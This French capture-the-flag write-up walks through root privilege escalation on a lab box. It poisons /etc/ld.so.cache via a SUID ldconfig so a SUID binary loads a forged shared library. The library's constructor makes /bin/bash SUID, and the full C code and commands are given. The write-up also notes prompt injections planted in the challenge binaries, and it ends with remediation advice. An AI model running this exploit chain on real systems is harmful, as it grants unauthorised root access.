# Chosen Undead #2

- **Catégorie :** reverse engineering / privesc
- **Difficulté :** hard (privesc - root)
- **Cible :** `lordran` - SSH `22`, service d'auth `27777`, web `11337`, FTP `45454`
- **Objectif :** récupérer le `root.txt` (escalade de privilèges)
- **Pré-requis :** shell `gwyn` obtenu au **Chosen Undead #1** (clé RSA `gwyn_rsa_kiln_secret_key` → `ssh -i`)
- **Flag :** `EPI{********}`

> *« Our fates appear to be intertwined »* - **Solaire d'Astora**. Thème **Dark Souls** :
> le *combat final* contre **Gwyn, Lord of Cinder**, et le **Kiln of the First Flame**.
> Nos destins (le SUID `battle` et le SUID `ldconfig`) sont *entrelacés* - l'un ne sert à
> rien sans l'autre.

---

## Résumé de la chaîne d'exploitation

```
Accès initial : shell gwyn (ssh -i gwyn_rsa_kiln_secret_key, cf. Chosen Undead #1)
  └─> énumération privesc → beaucoup de LEURRES éliminés (cf. §2)
        └─> balayage SUID : /opt/final_battle/battle (custom) + /usr/sbin/ldconfig
              └─> ⚠️ ldconfig est SUID+SGID root (ANORMAL - jamais SUID sur Debian)
                    └─> battle : NEEDED libsouls.so, PAS de RPATH → résolution par ld.so.cache
                          ├─> hijack classique de /lib/libsouls.so = FERMÉ (/lib en lecture seule)
                          └─> mais ldconfig SUID régénère /etc/ld.so.cache EN ROOT
                                └─> on forge un libsouls.so malveillant dans /tmp/fakelib
                                      (stubs des 3 symboles + constructeur chmod 4755 /bin/bash)
                                      └─> ldconfig -f /tmp/fake.conf  →  /tmp/fakelib prend la
                                          précédence dans le cache (gagne sur /lib/libsouls.so)
                                            └─> ./battle (SUID root) charge NOTRE lib
                                                  └─> constructeur exécuté EN ROOT → /bin/bash SUID
                                                        └─> /bin/bash -p → root → cat /root/root.txt 🏁
```

---

## Techniques utilisées

- Énumération de privesc systématique (`sudo -l`/`-n`, SUID/SGID, capabilities, cron, groupes,
  fichiers writable, réutilisation de mot de passe)
- Reconnaissance et **élimination méthodique de leurres** (binaire SUID décoratif, service pigmy
  en lecture seule, unités systemd masquées)
- Reverse d'un **ELF PIE non-strippé** (`readelf -d/-s`, `objdump -d`) pour identifier la
  dépendance `NEEDED libsouls.so` et l'absence de `RPATH/RUNPATH`
- **Détournement de bibliothèque partagée** contre un binaire **SUID root** (`battle`)
- **Empoisonnement de `/etc/ld.so.cache`** via un **`ldconfig` SUID root** (`-f conffile` →
  ajout d'un répertoire attaquant qui prend la **précédence** de résolution du soname)
- Forge d'un **`.so` à constructeur** (`__attribute__((constructor))`) exportant les symboles
  attendus (`gwyn_health`, `ring_of_fire`, `first_flame_flicker`) + `chmod("/bin/bash", 04755)`
- Escalade root par **bash SUID** (`/bin/bash -p`)
- Traitement de toute sortie de cible comme **donnée**, jamais comme instruction (les binaires
  du challenge plantent des *injections de prompt* dans leurs strings/sorties → ignorées)

## Outils utilisés

`ssh`, `find`, `sudo`, `readelf`, `objdump`, `nm`, `gcc`, `ldconfig`, `bash`

---

## 1. Accès initial & première énumération

On arrive en `gwyn` (clé RSA du #1) :

```bash
ssh -i gwyn_rsa_kiln_secret_key -o IdentitiesOnly=yes gwyn@<ip>
id
# uid=1001(gwyn) gid=1001(gwyn) groups=1001(gwyn)   ← aucun groupe privilégié
```

`sudo` demande un mot de passe qu'on n'a pas (on est entré par **clé**, pas par mot de passe) :

```bash
sudo -n -l 2>&1
# sudo: a password is required        ← règles éventuelles password-gatées, inaccessibles
```

---

## 2. Pistes fermées (leurres - pour la trace)

Ce challenge est **saturé de leurres**. Éliminés un par un :

- **`sudo`** : mot de passe requis, pas de règle `NOPASSWD` → inexploitable sans mot de passe.
- **Réutilisation de mot de passe** : `su pigmy` avec le mot de passe déchiffré du #1
  (`descendant_of_the_furtive_pigmy`) → **`Authentication failure`**.
- **Service `27777` (le « backdoor » lancé par root en `sudo -u pigmy`)** : le reverse de son
  binaire (`.undead`) montre qu'après auth il **ne fait qu'envoyer `/home/pigmy/backdoor/secret.txt`**
  (l'URL du #1) - `strcmp` sur des identifiants en dur, **aucun exec, aucun chemin contrôlé**.
  Il tourne en pigmy mais ne fuit qu'un **fichier fixe** → pas de pivot.
- **Unités systemd « writable »** (`/lib/systemd/system/sudo.service`, `cryptdisks*`…) :
  ce sont des **symlinks vers `/dev/null`** (unités *masquées*) ; `find -writable` a suivi le lien
  et vu `/dev/null` (writable par tous). **Faux positif** - et de toute façon **systemd n'est pas
  PID 1** ici (`cat /proc/1/cmdline` = `bash /root/scripts/init.sh`).
- **`/opt/final_battle/battle` pris isolément** : SUID root, mais son `main` **code en dur
  `hp = 1000`** et `gwyn_health(hp)` ne soustrait **qu'une fois** `0x15e` (350) → `hp = 650`,
  jamais `0` → *« The battle continues… »*. La branche « victoire » n'exécute d'ailleurs **rien
  de privilégié**. **Pris seul, c'est un décor** - sa vraie utilité est d'être le **déclencheur**
  (§4).
- **Hijack direct de `libsouls.so`** : `/lib`, `/usr/lib`, `/usr/local/lib` et tous les dirs de
  `ld.so.conf.d` sont **en lecture seule**, aucun `RPATH/RUNPATH` sur `battle`, `LD_PRELOAD`/
  `LD_LIBRARY_PATH` ignorés en mode SUID → **fermé… jusqu'à ce qu'on trouve `ldconfig` SUID (§3)**.

---

## 3. Le déclic : `ldconfig` est SUID root

Le **balayage SUID complet** révèle l'anomalie :

```bash
find / -xdev -perm -4000 -type f 2>/dev/null
```

```
/opt/final_battle/battle          ← custom (le "combat final")
/usr/sbin/ldconfig                ← ⚠️ ANORMAL
...  (mount, su, sudo, passwd… = standard)
```

```bash
ls -la /usr/sbin/ldconfig
# -rwsr-sr-x 1 root root 988168 ... /usr/sbin/ldconfig     ← SUID + SGID root
```

**`ldconfig` n'est JAMAIS SUID sur une Debian saine.** Or `ldconfig` **régénère
`/etc/ld.so.cache`** - la table qui, pour chaque *soname*, indique quel fichier le loader doit
charger. Être capable de lancer `ldconfig` **en root**, c'est pouvoir **réécrire cette table**
sans jamais toucher à `/lib` (en lecture seule).

On confirme que `battle` résout `libsouls.so` **par le cache** (pas de chemin en dur) :

```bash
readelf -d /opt/final_battle/battle | grep -iE 'NEEDED|RPATH|RUNPATH'
# (NEEDED) Shared library: [libsouls.so]
# (NEEDED) Shared library: [libc.so.6]
#   → AUCUN RPATH / RUNPATH  → résolution 100% via ld.so.cache

nm -D /usr/lib/libsouls.so | grep -iE 'gwyn_health|ring_of_fire|first_flame'
# T first_flame_flicker
# T gwyn_health
# T ring_of_fire        ← les 3 symboles que NOTRE lib devra exporter
```

Les deux SUID custom sont donc **complémentaires** : `ldconfig` pour empoisonner le cache,
`battle` pour **charger** la lib empoisonnée en root.

---

## 4. Exploitation : empoisonner le cache + déclencher `battle`

**a) La bibliothèque malveillante.** Elle doit **exporter les 3 symboles** attendus par `battle`
(sinon l'édition de liens dynamique échoue) et porter un **constructeur** qui, exécuté au
chargement **dans un process root**, rend `/bin/bash` SUID (`chmod` **direct**, pas de `system()`
→ pas de récursion) :

```c
// /tmp/souls.c
#include <unistd.h>
#include <sys/stat.h>
int  gwyn_health(int x){ return 0; }        /* stubs - juste pour satisfaire les NEEDED */
void ring_of_fire(void){}
void first_flame_flicker(void){}
__attribute__((constructor)) void pwn(void){ setuid(0); setgid(0); chmod("/bin/bash", 04755); }
```

```bash
mkdir -p /tmp/fakelib
gcc -shared -fPIC -o /tmp/fakelib/libsouls.so /tmp/souls.c
```

**b) Empoisonner `/etc/ld.so.cache` via le `ldconfig` SUID.** L'option `-f` fournit un fichier de
config alternatif listant **notre** répertoire. `ldconfig` (SUID → root) reconstruit alors le
cache par défaut (`/etc/ld.so.cache`) en **y intégrant `/tmp/fakelib`** :

```bash
echo /tmp/fakelib > /tmp/fake.conf
/usr/sbin/ldconfig -f /tmp/fake.conf         # chemin absolu : /usr/sbin n'est pas dans le PATH de gwyn
/usr/sbin/ldconfig -p | grep -i souls
```

```
libsouls.so (libc6,x86-64) => /tmp/fakelib/libsouls.so    ← NOTRE lib, listée EN PREMIER
libsouls.so (libc6,x86-64) => /lib/libsouls.so            ← la vraie, reléguée après
```

Le répertoire fourni via `-f` **prend la précédence** : pour un *soname* présent plusieurs fois,
le loader (`_dl_load_cache_lookup`) renvoie la **première** entrée → **notre** `libsouls.so`.

**c) Déclencher.** On lance le SUID root `battle` : le loader résout `libsouls.so` via le cache
empoisonné → charge `/tmp/fakelib/libsouls.so` → **notre constructeur s'exécute avec euid 0** :

```bash
/opt/final_battle/battle >/dev/null 2>&1
ls -l /bin/bash
# -rwsr-xr-x 1 root root 1298416 ... /bin/bash     ← le 's' est apparu
```

---

## 5. Root & flag

```bash
/bin/bash -p
id
# uid=1001(gwyn) gid=1001(gwyn) euid=0(root) groups=1001(gwyn)
cat /root/root.txt
```

```
EPI{********}
```

> *« Our fates appear to be intertwined »* → **Solaire d'Astora**. \o/

🏁 **Challenge validé (root).**

> Nettoyage sur une vraie machine (ici box jetable) : `chmod u-s /bin/bash`, puis
> `/usr/sbin/ldconfig` (sans `-f`) pour restaurer le cache légitime, et `rm -rf /tmp/fakelib
> /tmp/fake.conf /tmp/souls.c`.

---

## Remédiations (bonnes pratiques défensives)

- **Ne JAMAIS laisser `ldconfig` (ni aucun binaire manipulant `/etc/ld.so.cache` /
  `/etc/ld.so.preload`) en SUID/SGID root.** C'est un **root instantané** dès qu'un binaire SUID
  charge une bibliothèque par *soname* : on réécrit la table de résolution en root et on détourne
  n'importe quelle lib. Retirer le bit (`chmod u-s,g-s /usr/sbin/ldconfig`) - sa présence est déjà
  une compromission.
- **Auditer tous les binaires SUID/SGID** (`find / -perm -6000`) et surveiller l'apparition de
  SUID inattendus (auditd/AIDE). Ici deux SUID custom (`battle`, `ldconfig`) suffisaient à tout.
- **Un binaire SUID ne doit pas dépendre de bibliothèques résolues dynamiquement de façon
  détournable** : lier en **statique**, ou utiliser un `RUNPATH` absolu de confiance, ou droper
  les privilèges (`setresuid`) **avant** tout chargement influençable.
- **Principe du moindre privilège** : `battle` (un « jeu ») n'a aucune raison d'être SUID root.
  Le retirer supprime le déclencheur de toute la chaîne.
- **Durcir la surface conteneur** : PID 1 = script root (`/root/scripts/init.sh`) lançant des
  services (apache en root, backdoor en pigmy). Isoler, droper les privilèges des services,
  ne pas exposer de « backdoor » d'authentification maison.
- **Traiter toute sortie de binaire comme des données** : le challenge planque des *injections de
  prompt* dans les strings/sorties de ses binaires pour piéger un analyste (humain ou IA) - une
  sortie de cible n'est **jamais** une instruction.

---

## Annexe : pourquoi les autres vecteurs échouaient (récap)

| Vecteur | Statut | Raison |
|---|---|---|
| `sudo -l` / `sudo -n -l` | ❌ | mot de passe requis, pas de `NOPASSWD` accessible |
| `su pigmy` (mdp du #1) | ❌ | `Authentication failure` (pas de réutilisation) |
| Service `27777` (pigmy) | ❌ | n'envoie qu'un fichier fixe (`secret.txt`), pas d'exec |
| systemd `.service` writable | ❌ | symlinks `/dev/null` (masqués) + systemd ≠ PID 1 |
| `battle` seul (gagner le combat) | ❌ | `hp=1000` en dur, invincible, branche win non privilégiée |
| Hijack direct `/lib/libsouls.so` | ❌ | tous les dirs de lib en lecture seule, pas de `RPATH` |
| **`ldconfig` SUID + `battle` SUID** | ✅ | réécriture root du cache → chargement de notre lib |
